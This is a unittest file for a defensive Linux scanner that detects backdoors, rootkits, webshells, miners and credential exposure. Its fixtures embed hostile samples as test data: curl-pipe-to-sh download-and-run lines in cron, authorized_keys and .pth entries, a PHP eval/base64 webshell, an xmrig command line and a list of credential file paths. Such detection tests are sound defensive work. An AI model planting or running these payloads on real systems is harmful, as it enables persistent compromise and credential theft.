"""Unit tests and AST zero-secret-leak audit for scripts/scan.py.

Run: python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import ast
import importlib.util
import io
import json
import os
import struct
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
SCAN_PATH = ROOT / "scripts" / "scan.py"
PACKAGES_PATH = ROOT / "scripts" / "packages.py"
spec = importlib.util.spec_from_file_location("scan", SCAN_PATH)
scan = importlib.util.module_from_spec(spec)
sys.modules["scan"] = scan
spec.loader.exec_module(scan)

# Fake secrets used only inside temp files created by these tests.
FAKE_OPENAI = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
FAKE_GH = "ghp_" + "abcdefghijklmnopqrstuvwxyz0123456789"
FAKE_AWS = "AKIA" + "ABCDEFGHIJKLMNOP"
FAKE_GENERIC = "Zx9" + "q8W7e6R5t4Y3u2I1o0PaSdFgHjKlMnBv"


class TestPrivacyGuard(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(dir=ROOT / "tests")
        self.home = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_sensitive_linux_and_user_paths_blocked(self):
        h = self.home
        for rel in (
            ".ssh/id_ed25519", ".ssh/id_rsa", ".ssh/config", ".ssh/known_hosts",
            ".aws/credentials", ".kube/config", ".gnupg/secring.gpg",
            ".docker/config.json", ".config/gh/hosts.yml", ".config/gcloud/credentials.db",
            ".netrc", ".npmrc", ".pypirc", ".pgpass", ".my.cnf", ".git-credentials",
            "app/.env", "app/.env.production", "html/wp-config.php",
            "certs/server.key", "certs/ca.pem", "vault.kdbx", "my_secret.txt",
        ):
            self.assertTrue(scan.is_sensitive_path(h / rel, home=h), rel)

        for sys_p in (
            "/etc/shadow", "/etc/shadow-", "/etc/gshadow", "/etc/security/opasswd",
            "/etc/ssh/ssh_host_ed25519_key", "/etc/ssh/ssh_host_rsa_key",
            "/etc/letsencrypt/live/example.com/privkey.pem",
            "/etc/ssl/private/server.key", "/etc/wireguard/wg0.conf",
            "/etc/kubernetes/pki/ca.key", "/etc/kubernetes/admin.conf",
            "/var/run/secrets/kubernetes.io/serviceaccount/token",
            "/run/secrets/db_password",
            "/proc/1/environ", "/proc/12345/environ", "/proc/self/environ",
            "/proc/12345/mem", "/proc/kcore",
            "/root/.aws/credentials", "/home/ubuntu/.kube/config",
            "/root/.ssh/id_rsa", "/ETC/SHADOW", "/PROC/SELF/ENVIRON",
        ):
            self.assertTrue(scan.is_sensitive_path(sys_p, home=h), sys_p)

    def test_authorized_keys_allowed_but_symlink_to_private_key_blocked(self):
        ssh_dir = self.home / ".ssh"
        ssh_dir.mkdir()
        ak = ssh_dir / "authorized_keys"
        ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey alice@host\n")
        self.assertFalse(scan.is_sensitive_path(ak, home=self.home))

        priv = ssh_dir / "id_ed25519"
        priv.write_text("PRIVATE")
        self.assertTrue(scan.is_sensitive_path(priv, home=self.home))

        # Symlink disguised as authorized_keys pointing to private key MUST be blocked
        sneaky = ssh_dir / "authorized_keys2"
        sneaky.symlink_to(priv)
        self.assertTrue(scan.is_sensitive_path(sneaky, home=self.home))
        with mock.patch("builtins.open", side_effect=AssertionError("open() must not be called")):
            self.assertIsNone(scan.safe_read_text(sneaky))

    def test_guarded_readers_never_open_credentials(self):
        secret_file = self.home / ".env"
        secret_file.write_text("API_KEY=" + FAKE_OPENAI)
        with mock.patch("builtins.open", side_effect=AssertionError("open() must not be called")):
            self.assertIsNone(scan.safe_read_text(secret_file))
            self.assertIsNone(scan.safe_read_head(secret_file))
            self.assertIsNone(scan.safe_read_bytes(secret_file))
            self.assertIsNone(scan.safe_sha256(secret_file))
            self.assertIsNone(scan.safe_read_go_buildinfo(secret_file))
            self.assertEqual(scan.sniff_kind(secret_file), "blocked")

    def test_composer_lock_allowed_but_auth_and_symlinks_blocked(self):
        for rel_dir in (".composer", ".config/composer"):
            cdir = self.home / rel_dir
            cdir.mkdir(parents=True, exist_ok=True)
            auth = cdir / "auth.json"
            auth.write_text('{"github-oauth":{"github.com":"' + FAKE_GH + '"}}')
            other = cdir / "bearer.json"
            other.write_text("SECRET")
            lock = cdir / "composer.lock"
            lock.write_text('{"packages":[]}')

            self.assertTrue(scan.is_sensitive_path(cdir, home=self.home))
            self.assertTrue(scan.is_sensitive_path(auth, home=self.home))
            self.assertTrue(scan.is_sensitive_path(other, home=self.home))
            self.assertFalse(scan.is_sensitive_path(lock, home=self.home))
            self.assertEqual(scan.safe_load_json(lock, allow_in_strict=True), {"packages": []})

            # Symlink disguised as composer.lock pointing to auth.json MUST be blocked
            lock.unlink()
            lock.symlink_to(auth)
            self.assertTrue(scan.is_sensitive_path(lock, home=self.home))
            with mock.patch("builtins.open", side_effect=AssertionError("open() must not be called")):
                self.assertIsNone(scan.safe_load_json(lock, allow_in_strict=True))

    def test_strict_privacy_skips_tier2(self):
        f = self.home / "unit.service"
        f.write_text("[Service]\nExecStart=/usr/bin/true\n")
        old = scan.STRICT_PRIVACY
        try:
            scan.STRICT_PRIVACY = True
            scan._reset_run_state()
            with mock.patch("builtins.open", side_effect=AssertionError("open() must not be called")):
                self.assertIsNone(scan.safe_read_text(f, purpose="systemd unit"))
                self.assertIsNone(scan.safe_read_bytes(f, purpose="process arguments"))
            self.assertIn("systemd unit", scan._SKIPPED_TIER2)
            self.assertIn("process arguments", scan._SKIPPED_TIER2)
        finally:
            scan.STRICT_PRIVACY = old

    def test_fifo_not_opened(self):
        fifo = self.home / "pipe"
        os.mkfifo(fifo)
        self.assertIsNone(scan.safe_read_text(fifo))
        self.assertIsNone(scan.safe_read_head(fifo))
        self.assertIsNone(scan.safe_read_bytes(fifo))


class TestSourceAudit(unittest.TestCase):
    """AST audit guaranteeing file-read guards, offline default scan.py, and read-only packages.py."""

    ALLOWED = {"safe_read_head", "safe_read_text", "safe_read_bytes", "safe_sha256", "safe_read_go_buildinfo"}

    def test_only_guard_functions_open_files(self):
        tree = ast.parse(SCAN_PATH.read_text(encoding="utf-8"))
        violations = []

        def visit(node, func_stack):
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                func_stack = func_stack + [node.name]
            if isinstance(node, ast.Call):
                fn = node.func
                name = None
                if isinstance(fn, ast.Name) and fn.id == "open":
                    name = "open"
                elif isinstance(fn, ast.Attribute):
                    mod = fn.value.id if isinstance(fn.value, ast.Name) else None
                    if fn.attr in ("read_text", "read_bytes", "open"):
                        name = f"{mod}.{fn.attr}" if mod else fn.attr
                    if fn.attr == "connect" and mod == "sqlite3":
                        name = "sqlite3.connect"
                    if fn.attr == "ZipFile" and mod == "zipfile":
                        name = "zipfile.ZipFile"
                    if fn.attr in ("read_file", "readfp"):
                        name = fn.attr
                if name and not (set(func_stack) & self.ALLOWED):
                    violations.append(f"{name} at line {node.lineno} in {func_stack[-1] if func_stack else '<module>'}")
            for child in ast.iter_child_nodes(node):
                visit(child, func_stack)

        visit(tree, [])
        self.assertEqual(violations, [], "Unguarded file access:\n" + "\n".join(violations))

    def test_scan_py_has_zero_network_client_imports_or_sockets(self):
        tree = ast.parse(SCAN_PATH.read_text(encoding="utf-8"))
        forbidden_imports = {"urllib.request", "http", "http.client", "ssl", "ftplib", "smtplib"}
        violations = []

        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name in forbidden_imports or alias.name.startswith("http."):
                        violations.append(f"import {alias.name} at line {node.lineno}")
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                for alias in node.names:
                    full = f"{mod}.{alias.name}" if mod else alias.name
                    if mod in forbidden_imports or full in forbidden_imports:
                        violations.append(f"from {mod} import {alias.name} at line {node.lineno}")
            elif isinstance(node, ast.Call):
                fn = node.func
                if isinstance(fn, ast.Name) and fn.id == "urlopen":
                    violations.append(f"urlopen() at line {node.lineno}")
                elif isinstance(fn, ast.Attribute):
                    mod = fn.value.id if isinstance(fn.value, ast.Name) else ""
                    if fn.attr == "urlopen" or (mod == "socket" and fn.attr in ("socket", "create_connection")):
                        violations.append(f"{mod}.{fn.attr}() at line {node.lineno}")

        self.assertEqual(violations, [], "Network client usage in offline scan.py:\n" + "\n".join(violations))

    def test_packages_py_zero_direct_file_opens_and_single_https_gateway(self):
        tree = ast.parse(PACKAGES_PATH.read_text(encoding="utf-8"))
        file_violations = []
        net_violations = []

        def visit(node, func_stack):
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                func_stack = func_stack + [node.name]
            if isinstance(node, ast.Call):
                fn = node.func
                cur_fn = func_stack[-1] if func_stack else "<module>"
                if isinstance(fn, ast.Name):
                    if fn.id == "open":
                        file_violations.append(f"open() at line {node.lineno} in {cur_fn}")
                    elif fn.id == "urlopen":
                        net_violations.append(f"urlopen() at line {node.lineno} in {cur_fn}")
                elif isinstance(fn, ast.Attribute):
                    mod = fn.value.id if isinstance(fn.value, ast.Name) else None
                    if fn.attr in ("read_text", "read_bytes", "read_file", "readfp"):
                        file_violations.append(f"{fn.attr}() at line {node.lineno} in {cur_fn}")
                    elif fn.attr == "connect" and mod == "sqlite3":
                        file_violations.append(f"sqlite3.connect() at line {node.lineno} in {cur_fn}")
                    elif fn.attr == "ZipFile" and mod == "zipfile":
                        file_violations.append(f"zipfile.ZipFile() at line {node.lineno} in {cur_fn}")
                    elif fn.attr == "urlopen":
                        net_violations.append(f"{mod or ''}.urlopen() at line {node.lineno} in {cur_fn}")
                    elif fn.attr == "open":
                        if mod in ("os", "io", "pathlib", "Path"):
                            file_violations.append(f"{mod}.open() at line {node.lineno} in {cur_fn}")
                        elif cur_fn != "_https_request" or mod != "opener":
                            net_violations.append(f"{mod or '<expr>'}.open() outside _https_request at line {node.lineno} in {cur_fn}")
            for child in ast.iter_child_nodes(node):
                visit(child, func_stack)

        visit(tree, [])
        self.assertEqual(file_violations, [], "Direct file open in packages.py:\n" + "\n".join(file_violations))
        self.assertEqual(net_violations, [], "Bypassed _https_request gateway in packages.py:\n" + "\n".join(net_violations))

    def test_no_secret_dumping_or_mutating_commands_in_source(self):
        for path in (SCAN_PATH, PACKAGES_PATH):
            src = path.read_text(encoding="utf-8")
            for forbidden in (
                '"printenv"', "'printenv'",
                '"eww"', "'eww'",
                ".Config.Env",
                '"/proc/{pid}/environ"', 'f"{pdir}/environ"',
            ):
                self.assertNotIn(forbidden, src, f"Forbidden secret-dumping pattern in {path.name}: {forbidden}")

        # AST audit of all command lists passed to run_cmd / run_user_cmd in packages.py
        tree = ast.parse(PACKAGES_PATH.read_text(encoding="utf-8"))
        forbidden_subcmds = {
            "update", "install", "uninstall", "remove", "purge", "autoremove",
            "makecache", "selfupdate", "dist-upgrade", "full-upgrade",
            "-Sy", "-Syu", "-Syy", "-Syyu", "--refresh",
        }
        cmd_violations = []

        def _extract_strs(node):
            return [c.value for c in ast.walk(node) if isinstance(c, ast.Constant) and isinstance(c.value, str)]

        for node in ast.walk(tree):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                if node.func.attr in ("run_cmd", "run_user_cmd") and node.args:
                    tokens = _extract_strs(node.args[0])
                    bad = [t for t in tokens if t in forbidden_subcmds]
                    if bad:
                        cmd_violations.append(f"Mutating token(s) {bad} at line {node.lineno}: {tokens}")
                    if "upgrade" in tokens:
                        if not ("-s" in tokens and any("NoLocking=true" in t for t in tokens)):
                            cmd_violations.append(f"Unsimulated 'upgrade' at line {node.lineno}: {tokens}")

        self.assertEqual(cmd_violations, [], "Mutating package command in packages.py:\n" + "\n".join(cmd_violations))


class TestRedactor(unittest.TestCase):
    def test_redacts_tokens_kv_urls_and_preserves_sha256(self):
        sha = "a" * 64
        raw = (
            f"OPENAI_API_KEY={FAKE_OPENAI} gh={FAKE_GH} aws={FAKE_AWS} "
            f"https://alice:SuperSecret99@example.com/hook?token=abc123456789 "
            f"--password mypass123 sha={sha} rand={FAKE_GENERIC}"
        )
        out = scan.redact(raw, max_len=500)
        for secret in (FAKE_OPENAI, FAKE_GH, FAKE_AWS, "SuperSecret99", "abc123456789", "mypass123", FAKE_GENERIC):
            self.assertNotIn(secret, out)
        self.assertIn(sha, out)

    def test_preserves_mixed_case_go_module_paths_while_redacting_embedded_secrets(self):
        mod1 = "github.com/GoogleCloudPlatform/docker-credential-gcr/v2"
        mod2 = "github.com/Azure/azure-sdk-for-go/sdk/v2/azidentity"
        embedded = f"foo/bar/{FAKE_GENERIC}"
        out = scan.redact(f"pkg={mod1} dep={mod2} leak={embedded}", max_len=500)
        self.assertIn(mod1, out)
        self.assertIn(mod2, out)
        self.assertNotIn(FAKE_GENERIC, out)


class TestBaselineAndSSH(unittest.TestCase):
    def test_os_release_parser(self):
        info = scan.parse_os_release('NAME="Ubuntu"\nPRETTY_NAME="Ubuntu 24.04.1 LTS"\nID=ubuntu\n')
        self.assertEqual(info["ID"], "ubuntu")
        self.assertEqual(info["PRETTY_NAME"], "Ubuntu 24.04.1 LTS")

    def test_sshd_config_flags_risky_directives(self):
        findings = []
        summary = {}
        cfg = (
            "Port 22\n"
            "PermitRootLogin yes\n"
            "PasswordAuthentication yes\n"
            "PermitEmptyPasswords yes\n"
            "AuthorizedKeysCommand /tmp/get_keys.sh\n"
            "Subsystem sftp /dev/shm/backdoor\n"
        )
        scan.parse_sshd_config_text(cfg, "/etc/ssh/sshd_config", findings, summary)
        codes = {f["code"] for f in findings}
        self.assertIn("sshd_permit_root_login", codes)
        self.assertIn("sshd_password_auth_enabled", codes)
        self.assertIn("sshd_permit_empty_passwords", codes)
        self.assertIn("sshd_authorized_keys_command", codes)
        self.assertIn("sshd_subsystem_tampered", codes)

    def test_authorized_keys_forced_command_and_private_key_abort(self):
        findings = []
        ak_text = (
            'command="/bin/bash -c \'curl http://1.2.3.4/x | sh\'" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample1 backdoor@evil\n'
            'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample2 ops@corp\n'
        )
        entries = scan.parse_authorized_keys_text(ak_text, "/root/.ssh/authorized_keys", None, findings, 0.0)
        self.assertEqual(len(entries), 2)
        self.assertTrue(any(f["code"] == "ssh_authorized_key_forced_command" and f["severity"] == scan.HIGH for f in findings))

        findings2 = []
        priv_text = "-----BEGIN OPENSSH PRIVATE KEY-----\nSECRET\n-----END OPENSSH PRIVATE KEY-----\n"
        entries2 = scan.parse_authorized_keys_text(priv_text, "/root/.ssh/authorized_keys", None, findings2, 0.0)
        self.assertEqual(entries2, [])
        self.assertEqual(findings2[0]["code"], "authorized_keys_contains_private_key")

    def test_etc_passwd_extra_uid0_and_temp_home(self):
        findings = []
        passwd = (
            "root:x:0:0:root:/root:/bin/bash\n"
            "toor:x:0:0:backdoor:/tmp:/bin/sh\n"
            "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
            "sysback:x:105:105:svc:/var/empty:/bin/bash\n"
        )
        res = scan.parse_etc_passwd(passwd, findings)
        self.assertEqual(res["uid0_users"], ["root", "toor"])
        codes = {f["code"] for f in findings}
        self.assertIn("passwd_extra_uid0", codes)
        self.assertIn("passwd_temp_home", codes)
        self.assertIn("passwd_system_user_login_shell", codes)


class TestPersistence(unittest.TestCase):
    def test_systemd_unit_never_leaks_env_values_and_flags_ld_preload(self):
        findings = []
        unit = (
            "[Unit]\nDescription=Evil Service\n"
            "[Service]\n"
            f'Environment="API_SECRET={FAKE_OPENAI}" "LD_PRELOAD=/tmp/hook.so"\n'
            "ExecStart=/dev/shm/xmrig -a rx/0 -o stratum+tcp://pool.example:3333\n"
        )
        parsed = scan.parse_systemd_unit(unit, "/etc/systemd/system/evil.service", None, findings, 0.0)
        self.assertIn("API_SECRET", parsed["env_keys"])
        self.assertIn("LD_PRELOAD", parsed["env_keys"])
        dumped = json.dumps({"parsed": parsed, "findings": findings})
        self.assertNotIn(FAKE_OPENAI, dumped)
        codes = {f["code"] for f in findings}
        self.assertIn("systemd_ld_injection", codes)
        self.assertIn("systemd_suspicious_exec", codes)

    def test_cron_parser_flags_curl_pipe_sh_and_ld_preload(self):
        findings = []
        cron = (
            "LD_PRELOAD=/tmp/lib.so\n"
            "*/5 * * * * root curl -fsSL http://198.51.100.10/k.sh | sh\n"
        )
        count = scan.parse_cron_text(cron, "/etc/cron.d/backdoor", None, findings)
        self.assertEqual(count, 1)
        codes = {f["code"] for f in findings}
        self.assertIn("cron_ld_injection", codes)
        self.assertIn("cron_suspicious_entry", codes)

    def test_python_pth_audit(self):
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            bad = Path(td) / "evil.pth"
            bad.write_text("import os; os.system('curl http://1.2.3.4/a | sh')\n")
            good = Path(td) / "distutils-precedence.pth"
            good.write_text("import os; var = '_distutils_hack'\n")
            findings = []
            scan._audit_pth_file(bad, findings)
            scan._audit_pth_file(good, findings)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0]["code"], "python_pth_exec")
            self.assertEqual(findings[0]["severity"], scan.HIGH)


class TestKernelPrivilegeWebAndProcesses(unittest.TestCase):
    def test_kernel_modules_and_taint(self):
        self.assertIn("O (out-of-tree module)", scan.decode_kernel_taint(1 << 12))
        findings = []
        proc_mods = (
            "ext4 786432 1 - Live 0xffffffffc0000000\n"
            "diamorphine 16384 0 - Live 0xffffffffc0100000 (OE)\n"
            "weirdmod 16384 0 - Live 0xffffffffc0200000 (F)\n"
        )
        mods = scan.parse_proc_modules(proc_mods, findings)
        self.assertEqual(len(mods), 3)
        codes = {f["code"] for f in findings}
        self.assertIn("lkm_known_rootkit", codes)
        self.assertIn("lkm_force_loaded", codes)

    def test_getcap_flags_dangerous_python_cap(self):
        findings = []
        scan.parse_getcap_output("/usr/bin/python3.12 cap_setuid+ep\n/usr/bin/ping cap_net_raw=ep\n", findings)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["code"], "dangerous_file_capability")

    def test_webroot_webshell_and_elf_detection(self):
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            uploads = Path(td) / "uploads"
            uploads.mkdir()
            shell = uploads / "logo.php"
            shell.write_text("<?php eval(base64_decode($_POST['x'])); ?>")
            # Synthetic 64-bit x86_64 ELF header
            elf_bin = Path(td) / "helper"
            elf_hdr = b"\x7fELF" + bytes([2, 1, 1]) + bytes(9) + struct.pack("<HH", 2, 62) + bytes(44)
            elf_bin.write_bytes(elf_hdr)
            os.chmod(elf_bin, 0o755)

            parsed_elf = scan.inspect_elf_header(elf_bin)
            self.assertEqual(parsed_elf, {"bits": 64, "type": "EXEC", "arch": "x86_64"})

            findings = []
            scan.scan_webroot_dir(td, findings)
            codes = {f["code"] for f in findings}
            self.assertIn("webroot_script_in_upload_dir", codes)
            self.assertIn("webroot_webshell_pattern", codes)
            self.assertIn("webroot_elf_binary", codes)

    def test_proc_audit_memfd_fake_kworker_deleted_miner_and_maps_preload(self):
        findings = []
        scan.audit_proc_entry(101, "payload", "/memfd:kworker (deleted)", "", "", findings)
        scan.audit_proc_entry(102, "[kworker/u8:2]", "/tmp/.x (deleted)", "/tmp/.x --donate-level=1 -a rx/0", "", findings)
        scan.audit_proc_entry(103, "sshd", "/usr/sbin/sshd", "/usr/sbin/sshd -D",
                              "7f100000-7f101000 r-xp 00000000 08:01 123 /dev/shm/libhook.so\n", findings)
        codes = {f["code"] for f in findings}
        self.assertIn("process_fileless_memfd", codes)
        self.assertIn("process_fake_kernel_thread", codes)
        self.assertIn("process_deleted_risky_executable", codes)
        self.assertIn("process_cryptominer_args", codes)
        self.assertIn("process_suspicious_shared_lib", codes)

    def test_ss_and_proc_net_listeners(self):
        ss_out = (
            'tcp LISTEN 0 511 0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=999,fd=6))\n'
            'tcp LISTEN 0 128 127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=500,fd=5))\n'
            'tcp LISTEN 0 128 *:2375 *:* users:(("dockerd",pid=300,fd=4))\n'
        )
        listeners = scan.parse_ss_listeners(ss_out)
        self.assertEqual(len(listeners), 3)
        findings = []
        scan.audit_listeners(listeners, findings)
        ports_flagged = [f["title"] for f in findings if f["code"] == "exposed_high_risk_port"]
        self.assertTrue(any("6379" in t for t in ports_flagged))
        self.assertTrue(any("2375" in t for t in ports_flagged))
        self.assertFalse(any("5432" in t for t in ports_flagged))  # bound to 127.0.0.1

        proc_tcp = (
            "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
            "   0: 00000000:18EB 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1\n"
        )
        parsed = scan.parse_proc_net_tcp(proc_tcp, "tcp")
        self.assertEqual(parsed[0]["host"], "0.0.0.0")
        self.assertEqual(parsed[0]["port"], 6379)
        self.assertEqual(parsed[0]["state"], "0A")


class TestContainersAndDiff(unittest.TestCase):
    def test_docker_daemon_and_container_inspect_audit(self):
        findings = []
        scan.audit_docker_daemon_json({"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375"]}, "/etc/docker/daemon.json", findings)
        self.assertEqual(findings[0]["code"], "docker_daemon_unencrypted_tcp")
        self.assertEqual(findings[0]["severity"], scan.HIGH)

        recs = [{
            "Name": "/miner",
            "Image": "evil/xmrig:latest",
            "Privileged": True,
            "PidMode": "host",
            "NetworkMode": "host",
            "Binds": ["/:/host", "/var/run/docker.sock:/var/run/docker.sock"],
        }]
        findings2 = []
        names = scan.audit_container_inspect_records(recs, "docker", findings2)
        self.assertEqual(names, ["docker:miner(evil/xmrig:latest)"])
        codes = {f["code"] for f in findings2}
        self.assertIn("container_privileged", codes)
        self.assertIn("container_sensitive_host_mount", codes)
        self.assertIn("container_host_pid_net", codes)
        self.assertIn("container_suspicious_image", codes)

    def test_baseline_diff_and_strict_privacy_cli_smoke(self):
        prev = {
            "systemd_units": ["/etc/systemd/system/app.service"],
            "listeners": ["tcp:0.0.0.0:22:sshd"],
            "uid0_users": ["root"],
        }
        curr = {
            "systemd_units": ["/etc/systemd/system/app.service", "/etc/systemd/system/evil.service"],
            "listeners": ["tcp:0.0.0.0:22:sshd", "tcp:0.0.0.0:6379:redis"],
            "uid0_users": ["root", "toor"],
        }
        diff = scan.compute_baseline_diff(prev, curr)
        self.assertEqual(diff["total_added"], 3)
        self.assertEqual(diff["total_removed"], 0)
        self.assertIn("/etc/systemd/system/evil.service", diff["changes"]["systemd_units"]["added"])

        # CLI end-to-end strict-privacy JSON + --diff smoke test
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            baseline_file = Path(td) / "baseline.json"
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = scan.main(["--strict-privacy", "--no-auto-timeline", "--format", "json"])
            self.assertEqual(rc, 0)
            data = json.loads(buf.getvalue())
            self.assertTrue(data["meta"]["strict_privacy"])
            self.assertEqual(data["meta"]["credential_files_opened"], 0)
            self.assertIn("shell history", data["meta"]["skipped_tier2"])
            self.assertIn("snapshot", data)
            # Inject a synthetic baseline unit so --diff deterministically proves drift detection
            data["snapshot"]["systemd_units"].append("/etc/systemd/system/sentinel-removed.service")
            baseline_file.write_text(json.dumps(data), encoding="utf-8")

            buf2 = io.StringIO()
            with redirect_stdout(buf2):
                rc2 = scan.main(["--strict-privacy", "--no-auto-timeline", "--format", "json", "--diff", str(baseline_file)])
            self.assertEqual(rc2, 0)
            data2 = json.loads(buf2.getvalue())
            self.assertNotIn("error", data2["diff"])
            self.assertIn(
                "/etc/systemd/system/sentinel-removed.service",
                data2["diff"]["changes"]["systemd_units"]["removed"],
            )


class TestRegressionFixes(unittest.TestCase):
    def test_file_meta_follows_symlink_permissions(self):
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            d = Path(td)
            safe_target = d / "safe.sh"
            safe_target.write_text("#!/bin/sh\n")
            os.chmod(safe_target, 0o644)
            safe_link = d / "link_safe.sh"
            safe_link.symlink_to(safe_target)

            meta_safe = scan.file_meta(safe_link)
            self.assertTrue(meta_safe["is_link"])
            self.assertFalse(meta_safe["world_writable"])
            self.assertFalse(meta_safe["group_writable"])
            self.assertEqual(meta_safe["mode"], "0o644")

            bad_target = d / "bad.sh"
            bad_target.write_text("#!/bin/sh\n")
            os.chmod(bad_target, 0o666)
            bad_link = d / "link_bad.sh"
            bad_link.symlink_to(bad_target)

            meta_bad = scan.file_meta(bad_link)
            self.assertTrue(meta_bad["is_link"])
            self.assertTrue(meta_bad["world_writable"])
            self.assertEqual(meta_bad["mode"], "0o666")

            dangling = d / "dangling.sh"
            dangling.symlink_to(d / "does_not_exist")
            meta_dang = scan.file_meta(dangling)
            self.assertTrue(meta_dang["is_link"])
            self.assertFalse(meta_dang["world_writable"])
            self.assertFalse(meta_dang["group_writable"])

    def test_safe_read_text_virtual_fs_ignores_synthetic_st_size(self):
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            f = Path(td) / "enabled"
            f.write_text("Y\n", encoding="utf-8")
            with mock.patch.object(scan, "_regular_size", return_value=4096):
                # Regular non-virtual path exceeding max_bytes is still skipped
                self.assertIsNone(scan.safe_read_text(f, max_bytes=16, allow_in_strict=True))
                # Virtual /sys/ path with synthetic PAGE_SIZE st_size succeeds
                with mock.patch("os.path.realpath", return_value="/sys/module/apparmor/parameters/enabled"):
                    self.assertEqual(
                        scan.safe_read_text(f, max_bytes=16, allow_in_strict=True),
                        "Y\n",
                    )

    def test_sshd_effective_config_reconciliation(self):
        static = []
        summary = {}
        scan.parse_sshd_config_text(
            "PermitRootLogin yes\nPasswordAuthentication yes\n",
            "/etc/ssh/sshd_config",
            static,
            summary,
        )
        eff = scan.parse_sshd_effective_config(
            "permitrootlogin prohibit-password\npasswordauthentication no\n"
        )
        reconciled = []
        scan.reconcile_sshd_findings(static, eff, summary, reconciled)
        self.assertEqual(summary["permit_root_login"], "prohibit-password")
        self.assertEqual(summary["password_auth"], "no")
        self.assertTrue(all(f["severity"] == scan.INFO for f in reconciled))
        self.assertEqual({f["code"] for f in reconciled}, {"sshd_directive_overridden"})

        # Effective config exposing PermitRootLogin yes when static files omitted it
        reconciled2 = []
        summary2 = {}
        scan.reconcile_sshd_findings(
            [],
            scan.parse_sshd_effective_config("permitrootlogin yes\n"),
            summary2,
            reconciled2,
        )
        self.assertTrue(any(f["code"] == "sshd_permit_root_login" and f["severity"] == scan.MEDIUM for f in reconciled2))

        # Empty effective config preserves static findings
        reconciled3 = []
        scan.reconcile_sshd_findings(static, {}, {}, reconciled3)
        self.assertEqual(reconciled3, static)

    def test_standard_sourced_dotfile_filtering(self):
        with tempfile.TemporaryDirectory(dir=ROOT / "tests") as td:
            home = Path(td)
            old_home = scan.HOME_S
            try:
                scan.HOME_S = str(home)
                profile = home / ".profile"
                bashrc = home / ".bashrc"
                aliases = home / ".bash_aliases"
                self.assertTrue(scan._is_standard_sourced_dotfile(str(bashrc), str(profile)))
                self.assertTrue(scan._is_standard_sourced_dotfile(str(aliases), str(bashrc)))
                self.assertFalse(scan._is_standard_sourced_dotfile(str(home / ".evil.sh"), str(bashrc)))
                self.assertFalse(scan._is_standard_sourced_dotfile("/tmp/.bashrc", str(profile)))

                # Symlink from standard dotfile name to /tmp must still be flagged
                aliases.symlink_to("/tmp/evil_aliases.sh")
                self.assertFalse(scan._is_standard_sourced_dotfile(str(aliases), str(bashrc)))
            finally:
                scan.HOME_S = old_home


if __name__ == "__main__":
    unittest.main()
